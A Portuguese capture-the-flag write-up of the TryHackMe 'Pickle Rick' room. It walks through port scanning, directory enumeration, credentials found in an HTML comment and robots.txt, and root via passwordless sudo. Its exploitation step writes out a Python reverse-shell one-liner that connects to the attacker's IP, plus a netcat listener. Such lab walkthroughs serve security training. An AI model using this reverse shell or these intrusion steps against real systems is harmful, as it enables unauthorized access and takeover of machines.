# Pickle Rick — TryHackMe

- **Plataforma:** TryHackMe
- **Link:** https://tryhackme.com/r/room/picklerick
- **Objetivo:** Encontrar os três ingredientes secretos para reverter a poção do Rick.
- **Data estimada:** Abril/2024

---

## 1. Reconhecimento e Varredura

Inicialmente, executei o `nmap` para identificar as portas abertas no alvo:

```text
80/tcp  open  http
22/tcp  open  ssh
```

## 2. Enumeração Web

Ao acessar o site na porta `80`, encontrei a seguinte mensagem:

> **Help Morty!**
>
> Listen Morty... I need your help, I've turned myself into a pickle again and this time I can't change back! I need you to *BURRRP*... Morty, logon to my computer and find the last three secret ingredients to finish my pickle-reverse potion. The only problem is, I have no idea what the *BURRRRRRRRP* password was! Help Morty, Help!

Analisando o código-fonte HTML da página inicial, encontrei um comentário contendo o nome de usuário:

```html
<!--
  Note to self, remember username!

  Username: R1ckRul3s
-->
```

Em seguida, tentei enumerar diretórios com o `dirsearch`, mas ele não funcionou como esperado no ambiente. Optei então pelo `gobuster`:

```bash
gobuster dir -q -u 10.10.17.73 -w /usr/share/wordlists/dirb/big.txt -x php,asp,aspx,pl,js,html,xml,txt,pdf,jpg -t 100
```

Os diretórios e arquivos encontrados foram:

```text
/assets      ---> nada de interessante
/index.html  ---> nada de interessante
/login.php   ---> página de login
/robots.txt  ---> Wubbalubbadubdub
```

O conteúdo de `/robots.txt` (`Wubbalubbadubdub`) funcionou como senha para o usuário `R1ckRul3s` na página `/login.php`.

## 3. Exploração (Reverse Shell)

Após autenticar no painel, encontrei um campo para execução de comandos. Ao rodar `ls`, listei os arquivos disponíveis, porém alguns comandos (como `cat`) estavam bloqueados.

Verifiquei os binários disponíveis no sistema:

```bash
whereis python3
whereis nc
```

Como o servidor possuía `python3`, utilizei o [revshells.com](https://www.revshells.com/) para gerar uma *reverse shell*:

```bash
export RHOST="10.6.57.57"; export RPORT=8080; python3 -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
```

Na minha máquina, iniciei o *listener* com `netcat`:

```bash
nc -lvnp 8080
```

## 4. Captura das Flags e Escalação de Privilégios

Com o acesso à shell, verifiquei o diretório atual (`pwd`):

```text
/var/www/html
```

Listando o conteúdo (`ls`), encontrei:

```text
assets  clue.txt  denied.php  index.html  login.php  portal.php  robots.txt  Sup3rS3cretPickl3Ingred.txt
```

- **1º ingrediente (`/var/www/html/Sup3rS3cretPickl3Ingred.txt`):** `<FLAG_REDACTED>`
- **2º ingrediente (`/home/rick/`):** `<FLAG_REDACTED>`

Para buscar o último ingrediente, verifiquei as permissões de `sudo`:

```bash
sudo -l
```

Saída:

```text
(ALL) NOPASSWD: ALL
```

Como o usuário podia executar qualquer comando como `root` sem senha, elevei os privilégios com:

```bash
sudo su
```

- **3º ingrediente (`/root/`):** `<FLAG_REDACTED>`
